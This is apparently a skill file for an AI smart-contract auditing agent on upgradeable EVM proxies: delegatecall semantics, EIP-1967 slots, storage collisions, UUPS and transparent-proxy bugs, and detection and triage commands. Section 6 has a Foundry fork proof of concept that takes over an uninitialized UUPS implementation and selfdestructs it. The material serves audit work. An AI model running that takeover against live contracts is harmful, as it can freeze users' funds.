---
name: upgradeable_proxies
description: "EVM upgradeable proxies: delegatecall semantics, storage layout collisions, EIP-1967, UUPS _authorizeUpgrade, beacons, diamonds, metamorphic contracts, selector clashes; cast storage and slither layout diffs."
---

# Upgradeable Proxies

A proxy keeps the **state** (storage, balances, approvals); an implementation supplies the **code** via
`delegatecall`. Bugs here put the whole protocol at stake: attacker-controlled upgrade, storage corruption that
rewrites `owner`/balances/initialized flags, bricked proxies (frozen funds), or an unprotected implementation.
Real = unprivileged attacker (or a normal upgrade by trusted devs that *destroys* state — only in scope if the program
reviews upgrade safety, e.g. an upgrade in scope for a contest) can change code/state or freeze funds. Noise =
"admin can upgrade" (centralization). Read with `access_control_initialization` (initializers, implementation
takeover), `solidity_vulnerabilities`, `smart_contract_audit` (source retrieval and fork PoCs).

Related: `reentrancy` (guard state across proxies), `defi_exploits`.

## 1. Delegatecall semantics (the whole class follows from this)

`delegatecall(impl, data)` runs `impl`'s bytecode in the **caller's** storage, balance, `address(this)`, `msg.sender`
and `msg.value`. Consequences:
- Variables are addressed by **slot number**, not name. Proxy and implementation must agree on layout.
- `constructor` code in the implementation never runs for the proxy → state set there is empty in the proxy
  (`owner == 0`). Use `initialize` (see `access_control_initialization`). `immutable` and `constant` values
  are baked into the **implementation bytecode**, so they are the implementation's, shared by every proxy
  pointing to it, and change with every new implementation.
- `address(this)` inside implementation = proxy: `selfdestruct` in the implementation destroys the **proxy**
  (pre-Dencun) — but `selfdestruct` of the *implementation itself* (called directly) leaves proxies with no code
  → every call returns success with empty data and funds sit frozen.
- `extcodesize(address(this))` / `isContract(address(this))` checks and `codehash` pins differ for the proxy (minimal proxy
  bytecode) vs. the implementation.
- Context confusion: a function like `onlyProxy` (`require(address(this) != __self)`) in OZ UUPS prevents the
  implementation from being used directly; `notDelegated` does the reverse for `proxiableUUID`.
- Return data/revert bubbling: the proxy fallback must `returndatacopy` and `return/revert` faithfully; custom
  proxies in assembly that mis-handle `returndatasize == 0` or forget `revert` produce silent success.

## 2. EIP-1967 and slots

Standard unstructured slots (so the proxy's admin/impl do not collide with implementation vars):

| What | Slot |
|---|---|
| Implementation | `0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc` = `bytes32(uint(keccak256("eip1967.proxy.implementation")) - 1)` |
| Admin | `0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103` |
| Beacon | `0xa3f0ad74e5423aebfd80d3ef4346578335a9a72aeaee59ff6cb3582b35133d50` |
| OZ 4.x `Initializable` | normal storage: slot 0 (`_initialized` uint8 + `_initializing` bool) |
| OZ 5.x `Initializable` (ERC-7201) | `0xf0c57e16840df040f15088dc2f81fe391c3923bec73e23a9662efc9c229c6a00` |
| OZ 5.x `OwnableStorage` | `0x9016d09d72d40fdae2fd8ceac6b6234c7706214fd39c1cd1e609a0528c199300` |
| ERC-1822 UUPS `proxiableUUID` | `0xc5f16f0fcc639fa48a6947836d9850f504798523bf8c9a3a87d5876cf622bcf7` |

Read them (read-only RPC):
```bash
cast storage $PROXY 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc --rpc-url $RPC   # impl
cast storage $PROXY 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103 --rpc-url $RPC   # admin
cast implementation $PROXY --rpc-url $RPC ; cast admin $PROXY --rpc-url $RPC
cast storage $PROXY 0 --rpc-url $RPC ; cast storage $PROXY 1 ...          # raw slots; compare to layout
cast call $PROXY "proxiableUUID()(bytes32)" --rpc-url $RPC               # on the IMPLEMENTATION; UUPS => 0x360894...
cast code $PROXY --rpc-url $RPC | head -c 200                            # minimal proxy? 363d3d373d3d3d363d73<impl>5af4...
```
Not EIP-1967 (older OZ `AdminUpgradeabilityProxy` using `org.zeppelinos.proxy.implementation`, Compound `Unitroller`
with storage slot 0/1 for admin/impl, custom proxies, Gnosis Safe proxy `masterCopy` at slot 0, Audius). Blockscout's
`/api/v2/smart-contracts/$A` lists `implementations[]` for every known pattern. If an "implementation" slot is empty,
look at slot 0 and the code (`DELEGATECALL` target literal or beacon).

Pre-1967 custom proxies put `owner`/`implementation` in **normal slots 0/1**, so the implementation's own `uint` at slot 0 overwrites the admin.

## 3. Storage layout collisions

### 3.1 Across upgrades
v2 must keep v1's layout and only **append**. Dangerous changes:
- Insert/delete/reorder a variable → everything after shifts: `owner` ← a user-controlled balance, `paused` ← total supply.
- Change type size/packing (`uint128, uint128` → `uint256`; `bool` + `address` packed in one slot).
- Change base contract inheritance order (C3 linearization changes slot order!) or add a variable to a parent.
- Change `uint8 _initialized` semantics in OZ 4.x → 5.x (see below).
- Struct/array/mapping elements: adding a field to a struct that sits **inside an array or mapping** shifts later elements; adding to the end of a top-level struct that is followed by other variables overlaps them.
- Remove "unused" `__gap` or shrink it incorrectly. A parent's `uint256[50] __gap` must shrink by exactly the vars added.
- Replace `immutable` with storage var (new slot, but value unset) or vice versa (value now baked in; slot becomes dead).

## 4. Proxy flavours and their bugs

### 4.1 Transparent proxy (OZ)
Admin calls route to proxy functions (`upgradeTo`, `changeAdmin`); non-admin calls go to the implementation. Bugs:
- **Selector clash**: an implementation function with the same 4-byte selector as a proxy admin function (4 bytes = brute-forceable; the textbook case is `collate_propagate_storage(bytes16)` colliding with `burn(uint256)`, both `0x42966c68`) is **unreachable** for non-admins or, reversed, lets users hit admin functions. Compute: `cast sig "func(...)"` for every external implementation signature and compare with the proxy's. Compiler checks collisions inside one contract, not across proxy/implementation.
- Admin address also used as a regular user: admin cannot call implementation functions (calls revert `ProxyDeniedAdminAccess` in OZ 5) — if the admin is the same contract as a core protocol component that must call into the implementation → permanent revert (freeze/DoS).
- `ProxyAdmin` ownership: `ProxyAdmin.owner()` is `Ownable` (see Ownable2Step bugs). Compromise of ProxyAdmin owner = upgrade.
- OZ 5 per-proxy `ProxyAdmin` created in the constructor, `admin` immutable semantics: `changeAdmin` removed.
- Old (<4.x) `TransparentUpgradeableProxy.upgradeTo` vs `upgradeToAndCall` with `payable` data: `upgradeToAndCall` executes arbitrary `delegatecall(data)` in the *proxy* — dev tooling that calls it with an attacker-supplied `data` is takeover.

### 4.2 UUPS (ERC-1822/1967)
Upgrade logic lives in the **implementation**; the proxy has only fallback.
- **Missing/empty `_authorizeUpgrade`** (`function _authorizeUpgrade(address) internal override {}`) → anyone calls `upgradeToAndCall(evil, data)` on the proxy. The most common Critical here. Check the access modifier on the *override*, not on the abstract base.
- **Upgrade logic removed in a new version** (v2 forgets to inherit `UUPSUpgradeable`) → `upgradeTo` no longer exists, **the proxy is permanently frozen**. OZ's `upgradeTo` checks `proxiableUUID` of the new implementation to prevent this; custom versions without it brick.
- **`_authorizeUpgrade` permits a non-owner** via role misconfig (see AccessControl) or `msg.sender == address(this)` self-check reachable by `multicall`.
- **Uninitialized implementation**: anyone becomes `owner`, calls `upgradeToAndCall` on the *implementation*; pre-Cancun payload `selfdestruct` destroys it → all proxies bricked. See `access_control_initialization` §3.3. Fix: `_disableInitializers()` in the constructor.
- `upgradeToAndCall(newImpl, data)` `data` executes via `delegatecall` in the proxy: a malicious or buggy `newImpl` reaches proxy storage. Also `payable` → `msg.value` stuck.
- `proxiableUUID` mismatch or `onlyProxy` missing: calling `upgradeTo` on the implementation directly must revert (`UUPSUnauthorizedCallContext`); if it works, the attacker upgrades *the implementation address* itself.
- Version skew: OZ < 4.5 UUPS `_upgradeToAndCallSecure` rollback test vs. later `_upgradeToAndCallUUPS`. OZ 4.1.0–4.3.1 vulnerable to uninitialized-impl takeover (advisory Sept 2021).

## 5. Detection

```bash
# 1. Identify proxy kind, impl, admin, beacon — see §2 cast commands, and:
curl -s "https://eth.blockscout.com/api/v2/smart-contracts/$A" | jq '.implementations, .proxy_type'
# 2. Static
slither . --detect unprotected-upgrade,controlled-delegatecall,delegatecall-loop,suicidal,uninitialized-state,msg-value-loop
slither . --print function-summary --print vars-and-auth          # auth on _authorizeUpgrade / upgradeTo / diamondCut
slither-check-upgradeability . MyContract --proxy-name MyProxy    # checks: initializer, constructor, state-var initial values, layout, function-id collision
slither-check-upgradeability . V1 --new-contract-name V2          # compare versions
# 3. Selector clash proxy vs implementation
slither . --print function-id                                     # all selectors per contract
cast sig "upgradeTo(address)" ; cast 4byte 0x3659cfe6
# 4. Source greps
grep -rnE "_authorizeUpgrade|upgradeTo|upgradeToAndCall|UUPSUpgradeable|_disableInitializers|__gap|delegatecall|selfdestruct|create2|diamondCut|IBeacon" src
grep -rnE "constructor\s*\(" src                                  # in an upgradeable context: state set here is lost
```

## 6. Exploitation — Foundry fork PoCs

**(a) UUPS implementation takeover** (see access skill for the initialize details). The destruction goes in
`setUp()`: `selfdestruct` only removes code when the transaction ends, so inside one test function
`code.length` is still non-zero. This only bricks on a chain without Cancun (`--evm-version shanghai`);
on a Cancun chain show what else the takeover reaches (funds or roles held by the implementation).
```solidity
address impl;
function setUp() public {
    vm.createSelectFork(vm.envString("RPC"), BLOCK);
    impl = address(uint160(uint(vm.load(PROXY, 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc))));
    address me = makeAddr("attacker");
    vm.startPrank(me);
    IUUPS(impl).initialize(me);                                   // implementation uninitialized
    IUUPS(impl).upgradeToAndCall(address(new Kill()), abi.encodeCall(Kill.boom, ()));
    vm.stopPrank();
}
function test_impl_destroyed() public view { assertEq(impl.code.length, 0); }  // proxy calls now return empty
contract Kill { function boom() external { selfdestruct(payable(msg.sender)); } function proxiableUUID() external pure returns (bytes32) { return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc; } }
```
`vm.etch`/`vm.store` are fine to set up local state (e.g. simulate post-upgrade layout) but the PoC must start from real forked state; do not "set owner" with `vm.store` as the exploit.

## 7. Variants and version notes
- OZ Contracts Upgradeable: 4.x `Initializable` with `_disableInitializers()` since 4.6 (4.3.2 first mitigation); 5.x `ERC1967Utils`, `UUPSUpgradeable.UPGRADE_INTERFACE_VERSION = "5.0.0"`, `ProxyAdmin` per transparent proxy; `AccessControlDefaultAdminRules`.
- Solady `UUPSUpgradeable` (assembly): `_authorizeUpgrade` is still the single hook; `ERC1967Factory` deploys deterministic proxies with admin front-run risk on `deployDeterministic`.
- Compiler: `via-ir` does not change storage layout. `transient` variables (0.8.28+; `tstore` in assembly from 0.8.24) have a separate layout: `forge inspect <C> transientStorageLayout`.
- EVM: Dencun (EIP-6780) 2024-03; Pectra (EIP-7702) 2025-05 — delegated EOAs have code `0xef0100‖addr`; "implementation" for EOA delegation is chosen by the EOA owner, not a protocol proxy but the same trust problem applies to contracts checking `code.length`. L2s adopt Cancun separately — verify chain and block.
- Beacon/TransparentProxy changes in OZ 5 (`ProxyAdmin` immutable); old projects still on 4.x `changeAdmin`.
- Vyper proxies: `create_minimal_proxy_to`, blueprints (EIP-5202) — blueprint preamble `0xFE71` check.
- Safe proxy: `masterCopy` at slot 0; `setup()` must be called; Safe `FallbackManager`/`ModuleManager` use `delegatecall` for modules (`execTransactionFromModule` with Operation.DelegateCall).
- Upgrade-safety checkers: OpenZeppelin Upgrades plugin validations (hardhat/foundry `Upgrades.deployUUPSProxy`) catch many layout errors; absent in many repos.

## 8. Tooling in the sandbox
```bash
cast storage / cast implementation / cast admin / cast code / cast call / cast logs / cast sig / cast 4byte
forge inspect <file:Contract> storageLayout|methodIdentifiers|bytecode     # layouts & selectors
slither-check-upgradeability, slither-read-storage, slither --print function-id,variable-order,vars-and-auth
solc-select install 0.8.20 && solc-select use 0.8.20 ; solc --storage-layout
heimdall decompile $A         # for unverified proxy targets; look for DELEGATECALL targets and slot constants
forge test --fork-url $RPC --fork-block-number N --evm-version cancun
anvil --fork-url $RPC --fork-block-number N                  # interactive local fork with cast
halmos --function check_layout_preserved                     # optional
```
OpenZeppelin's validator is optional (`npx @openzeppelin/upgrades-core validate`, fetched from npm); `slither-check-upgradeability` and a `forge inspect` diff cover the same ground.
All on-chain interactions are read-only or on a local fork.

## 9. Proof standard and triage
- Prove with a fork test starting from live state: (1) unauthorized upgrade or takeover executed and funds moved/frozen, or (2) a concrete upgrade simulation where layout shift corrupts a named variable and shows loss. A layout diff alone is not enough unless the program is an upgrade review.
- Severity: unprotected upgrade/uninitialized-impl takeover with funds at risk = Critical; implementation brick = High/Critical (pre-Dencun) or Low post-Dencun without consequence; collision exploitable by users = Critical; collision only on a future upgrade by trusted devs = Medium/Low (prevention) unless in an upgrade-scoped audit.
- Common invalid: "owner can upgrade" (centralization); uninitialized implementation with no assets and no delegatecall surface; theoretical selector collision with no reachable function; known issue in prior audit; mocks/test contracts.
- Never initialize, upgrade, or `selfdestruct` against live contracts; for urgent live exposures (uninitialized implementation holding funds) report immediately.

## Tells from real findings
- UUPS uninitialized-implementation advisory: any holder of an uninitialized UUPS implementation could set themselves as upgrader and `delegatecall`→`selfdestruct`; OpenZeppelin initialized 150+ implementations and shipped `_disableInitializers` (OpenZeppelin forum, Sept 2021; OZ 4.1.0–4.3.1).
- Harvest Finance uninitialized proxies: uninitialized implementation contracts of Uniswap V3 vault proxies, reported through Immunefi, $200k bounty (Immunefi: Harvest Finance bugfix review).

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/storage_layout_collisions.md`:

- `references/storage_layout_collisions.md` — the rest of "3. Storage layout collisions": 3.2 Between proxy and implementation (non-1967); 3.3 Between delegatecalled modules/libraries/diamonds; 3.4 Namespaced storage / ERC-7201; 3.5 Detecting with tools.
- `references/proxy_flavours_and_their_bugs.md` — the rest of "4. Proxy flavours and their bugs": 4.3 Beacon proxies; 4.4 Minimal proxies (EIP-1167 clones); 4.5 Diamonds (EIP-2535); 4.6 Metamorphic contracts (CREATE2 + selfdestruct); 4.7 Immutables and constructors in implementations; 4.8 Upgrade process hazards (in scope for contests that revi.
- `references/detection.md` — the rest of "5. Detection" (the later part of that section).
- `references/exploitation_foundry_fork_pocs.md` — the rest of "6. Exploitation — Foundry fork PoCs" (the later part of that section).
- `references/tells_from_real_findings.md` — the rest of "Tells from real findings" (the later part of that section).
